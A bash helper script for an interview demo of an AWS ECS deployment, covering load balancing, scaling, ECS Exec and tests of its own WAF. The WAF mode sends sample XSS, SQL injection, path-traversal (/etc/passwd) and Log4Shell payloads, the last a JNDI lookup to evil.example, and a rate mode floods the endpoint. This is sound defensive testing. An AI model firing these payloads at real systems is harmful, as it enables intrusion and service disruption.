#!/usr/bin/env bash
# Interview demo helper.
#   ./scripts/demo.sh lb     - 10 requests, shows the ALB spreading them across tasks/AZs
#   ./scripts/demo.sh waf    - fires XSS / SQLi / Log4Shell payloads, expect 403s
#   ./scripts/demo.sh rate   - hammers the ALB until the WAF rate rule returns 429
#   ./scripts/demo.sh exec   - ECS Exec into a running task
#   ./scripts/demo.sh scale N - set desired count to N and watch tasks come up
#   ./scripts/demo.sh watch  - 1 req/s showing task + build; run during a deploy to watch it roll
# URL defaults to `terraform output -raw app_url`; override with URL=... ./scripts/demo.sh lb
set -euo pipefail

cd "$(dirname "$0")/.."
URL="${URL:-$(terraform output -raw app_url)}"
MODE="${1:-lb}"

case "$MODE" in
  lb)
    echo "Hitting $URL/whoami.txt 10 times..."
    for i in $(seq 1 10); do
      printf '%2d  %s\n' "$i" "$(curl -s "$URL/whoami.txt")"
      sleep 0.3
    done
    ;;

  watch)
    echo "Polling $URL/whoami.txt every second (Ctrl+C to stop). Push a change to app/ and watch the build roll over..."
    while true; do
      printf '%s  %s\n' "$(date +%H:%M:%S)" "$(curl -s --max-time 2 "$URL/whoami.txt" || echo 'no response')"
      sleep 1
    done
    ;;

  waf)
    check() {
      local label="$1"; shift
      printf '%-28s -> HTTP %s\n' "$label" "$(curl -s -o /dev/null -w '%{http_code}' "$@")"
    }
    check "Normal request"        "$URL/"
    check "XSS in query string"   "$URL/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
    check "SQLi in query string"  "$URL/?id=1%27%20OR%20%271%27%3D%271"
    check "Log4Shell in header"   -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$URL/"
    check "Path traversal"        --path-as-is "$URL/../../etc/passwd"
    ;;

  rate)
    echo "Sending requests until WAF rate limit kicks in (can take ~30-60s to trigger)..."
    for i in $(seq 1 600); do
      code=$(curl -s -o /dev/null -w '%{http_code}' "$URL/whoami.txt")
      printf '\r%4d requests, last status %s' "$i" "$code"
      if [[ "$code" == "429" ]]; then
        echo; echo "Blocked by RateLimitPerIP after $i requests."
        exit 0
      fi
      sleep 0.1
    done
    echo; echo "Not blocked yet - WAF aggregation can lag, try again."
    ;;

  exec)
    CLUSTER=$(terraform output -raw cluster_name)
    TASK=$(aws ecs list-tasks --cluster "$CLUSTER" --query 'taskArns[0]' --output text)
    echo "Exec into $TASK (needs the Session Manager plugin installed locally)"
    aws ecs execute-command --cluster "$CLUSTER" --task "$TASK" --container app --interactive --command "/bin/sh"
    ;;

  scale)
    N="${2:?usage: demo.sh scale <count>}"
    CLUSTER=$(terraform output -raw cluster_name)
    SERVICE=$(terraform output -raw service_name)
    aws ecs update-service --cluster "$CLUSTER" --service "$SERVICE" --desired-count "$N" >/dev/null
    echo "Desired count set to $N (autoscaling min/max still applies). Watching..."
    for _ in $(seq 1 20); do
      aws ecs describe-services --cluster "$CLUSTER" --services "$SERVICE" \
        --query 'services[0].{desired:desiredCount,running:runningCount,pending:pendingCount}' --output text
      sleep 6
    done
    ;;

  *)
    sed -n '2,10p' "$0"; exit 1
    ;;
esac
